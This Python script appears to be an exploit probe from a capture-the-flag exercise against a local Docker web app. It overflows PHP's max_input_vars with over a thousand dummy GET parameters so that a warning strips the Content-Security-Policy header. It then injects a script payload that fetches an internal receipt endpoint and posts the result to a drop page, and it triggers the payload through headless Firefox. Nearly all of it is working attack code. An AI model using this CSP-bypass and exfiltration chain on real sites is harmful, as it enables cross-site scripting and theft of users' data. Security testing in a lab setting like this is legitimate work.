#!/usr/bin/env python3
from __future__ import annotations

import html
import http.client
import json
import os
import re
import shlex
import socket
import struct
import subprocess
import time
import urllib.parse
from pathlib import Path


ROOT = Path(__file__).resolve().parent
APP_PORT = int(os.environ.get("APP_PORT", "28080"))
REVIEW_PORT = int(os.environ.get("REVIEW_PORT", "28081"))
CONTAINER = "xdd-codex08-local"
OUT_JSON = ROOT / "109_get_max_input_vars_csp_strip_probe.json"
OUT_TXT = ROOT / "109_get_max_input_vars_csp_strip_probe.out"
SLOT = "codex109_get_max_input_vars"
MARKER = "COD109_GET_MAX_INPUT_VARS"


def run(cmd, *, env=None, timeout=60):
    return subprocess.run(
        cmd,
        cwd=ROOT,
        env=env,
        text=True,
        stdout=subprocess.PIPE,
        stderr=subprocess.STDOUT,
        timeout=timeout,
    )


def docker_running() -> bool:
    p = run(["docker", "inspect", "-f", "{{.State.Running}}", CONTAINER], timeout=15)
    return p.returncode == 0 and p.stdout.strip() == "true"


def wait_app(timeout_s=20) -> bool:
    deadline = time.time() + timeout_s
    while time.time() < deadline:
        try:
            with socket.create_connection(("127.0.0.1", APP_PORT), timeout=2) as s:
                s.sendall(b"GET / HTTP/1.1\r\nHost: 127.0.0.1\r\nConnection: close\r\n\r\n")
                if b"HTTP/" in s.recv(64):
                    return True
        except Exception:
            time.sleep(0.25)
    return False


def ensure_stack() -> dict:
    preexisting = docker_running()
    if preexisting and wait_app(3):
        return {"started": False, "preexisting": True, "build_output": "already running"}
    env = os.environ.copy()
    env["APP_PORT"] = str(APP_PORT)
    env["REVIEW_PORT"] = str(REVIEW_PORT)
    p = run(["bash", "02_build_run_local_stack.sh"], env=env, timeout=180)
    return {"started": p.returncode == 0 and wait_app(10), "preexisting": preexisting, "build_rc": p.returncode, "build_output": p.stdout[-4000:]}


def cleanup_stack(stack: dict) -> None:
    if stack.get("started") and not stack.get("preexisting"):
        run(["docker", "rm", "-f", CONTAINER], timeout=20)


def http_req(method: str, path: str, body: bytes = b"", headers: dict | None = None, limit=1_000_000) -> dict:
    conn = http.client.HTTPConnection("127.0.0.1", APP_PORT, timeout=20)
    try:
        conn.request(method, path, body=body, headers=headers or {})
        resp = conn.getresponse()
        data = resp.read(limit)
        return {"status": resp.status, "headers": {k.lower(): v for k, v in resp.getheaders()}, "body": data}
    finally:
        conn.close()


def create_raw_note() -> str:
    name = b"''''" + struct.pack("<H", 0x1800)
    body = b"name=" + urllib.parse.quote_from_bytes(name).encode() + b"&memo="
    resp = http_req("POST", "/draft.php", body, {"Content-Type": "application/x-www-form-urlencoded"})
    loc = resp["headers"].get("location", "")
    if resp["status"] != 303 or "id=" not in loc:
        raise RuntimeError(f"draft failed: {resp['status']} {loc!r} {resp['body'][:120]!r}")
    return loc


def clear_drop(slot: str) -> None:
    php = "php -r 'require \"/var/www/html/src/common.php\"; @unlink(drop_path(" + json.dumps(slot) + "));'"
    run(["docker", "exec", CONTAINER, "bash", "-lc", php], timeout=20)


def read_drop(slot: str) -> str:
    resp = http_req("GET", "/drop.php?" + urllib.parse.urlencode({"slot": slot}))
    text = resp["body"].decode("utf-8", "replace")
    m = re.search(r"<pre>(.*?)</pre>", text, re.S | re.I)
    return html.unescape(m.group(1)) if m else ""


def js_payload(slot: str) -> str:
    q = urllib.parse.quote(slot)
    return (
        "<script>"
        "fetch('http://127.0.0.1:9100/archive/receipt')"
        ".then(r=>r.text())"
        f".then(t=>fetch('/drop.php?slot={q}',{{method:'POST',body:{json.dumps(MARKER + ':')}+t}}))"
        f".catch(e=>fetch('/drop.php?slot={q}',{{method:'POST',body:'ERR:'+e}}))"
        "</script>"
    )


def build_path(loc: str, dummy_count: int, repeated: bool = True) -> str:
    parsed = urllib.parse.urlparse(loc)
    qs = urllib.parse.parse_qs(parsed.query)
    note_id = qs["id"][0]
    params = [("id", note_id), ("carry", js_payload(SLOT))]
    if repeated:
        params.extend(("a", "") for _ in range(dummy_count))
    else:
        params.extend((f"a{i}", "") for i in range(dummy_count))
    return "/view.php?" + urllib.parse.urlencode(params)


def summarize_response(label: str, resp: dict) -> dict:
    text = resp["body"].decode("utf-8", "replace")
    csp = resp["headers"].get("content-security-policy", "")
    return {
        "label": label,
        "status": resp["status"],
        "csp": csp,
        "body_len": len(resp["body"]),
        "has_warning": "Input variables exceeded" in text or "<b>Warning</b>" in text or "Warning:" in text,
        "has_script": "<script>" in text.lower(),
        "has_marker": MARKER in text,
        "has_flag": "NHNC{" in text,
        "body_prefix": text[:500],
    }


def run_firefox_internal(path: str, timeout: int = 12) -> dict:
    url = "http://127.0.0.1:8080" + path
    cmd = f"""
set -euo pipefail
profile="$(mktemp -d /tmp/codex109.XXXXXX)"
timeout {timeout}s firefox-esr --headless --new-instance --no-remote --profile "$profile" \
  --screenshot /tmp/codex109.png {shlex.quote(url)} >/tmp/codex109.out 2>/tmp/codex109.err || true
sleep 1
cat /tmp/codex109.out /tmp/codex109.err || true
rm -rf "$profile"
"""
    p = run(["docker", "exec", CONTAINER, "bash", "-lc", cmd], timeout=timeout + 8)
    return {"returncode": p.returncode, "stdout_tail": p.stdout[-1200:]}


def main() -> int:
    stack = ensure_stack()
    report: dict = {"approach": "GET max_input_vars startup-warning CSP strip for raw-carry script", "stack": stack, "slot": SLOT, "marker": MARKER}
    try:
        if not docker_running():
            raise RuntimeError("container not running")
        loc = create_raw_note()
        report["note_location"] = loc
        cases = [
            ("baseline", build_path(loc, 0)),
            ("repeated_999", build_path(loc, 999, True)),
            ("repeated_1001", build_path(loc, 1001, True)),
            ("repeated_1100", build_path(loc, 1100, True)),
            ("unique_1001", build_path(loc, 1001, False)),
        ]
        rows = []
        for label, path in cases:
            resp = http_req("GET", path)
            row = summarize_response(label, resp)
            row["path_len"] = len(path)
            row["path_sample"] = path[:260]
            rows.append(row)
        report["direct_cases"] = rows

        best = next((path for label, path in cases if label == "repeated_1100"), cases[-1][1])
        clear_drop(SLOT)
        before = read_drop(SLOT)
        ff = run_firefox_internal(best)
        time.sleep(2)
        after = read_drop(SLOT)
        report["firefox"] = {"path": best, "path_len": len(best), "before": before, "after": after, "firefox": ff}
        report["summary"] = {
            "direct_csp_free_active": [r["label"] for r in rows if not r["csp"] and r["has_warning"] and r["has_script"] and r["has_marker"]],
            "firefox_drop_hit": bool(after),
            "firefox_has_marker": MARKER in after,
            "firefox_has_local_receipt": "NHNC{codex08_local_receipt_dom_clobber}" in after,
            "firefox_after": after[:300],
        }
    except Exception as exc:
        report["exception"] = {"type": type(exc).__name__, "message": str(exc)}
    finally:
        cleanup_stack(stack)
    OUT_JSON.write_text(json.dumps(report, indent=2, sort_keys=True), encoding="utf-8")
    lines = [
        "# GET max_input_vars CSP strip probe",
        "summary=" + json.dumps(report.get("summary"), sort_keys=True),
        f"exception={report.get('exception')}",
    ]
    for row in report.get("direct_cases", []):
        lines.append(f"{row['label']}: status={row['status']} csp={'yes' if row['csp'] else 'no'} warning={row['has_warning']} script={row['has_script']} marker={row['has_marker']} path_len={row['path_len']}")
    if "firefox" in report:
        lines.append(f"firefox_after={report['firefox']['after']!r}")
    OUT_TXT.write_text("\n".join(lines) + "\n", encoding="utf-8")
    print(OUT_TXT.read_text())
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
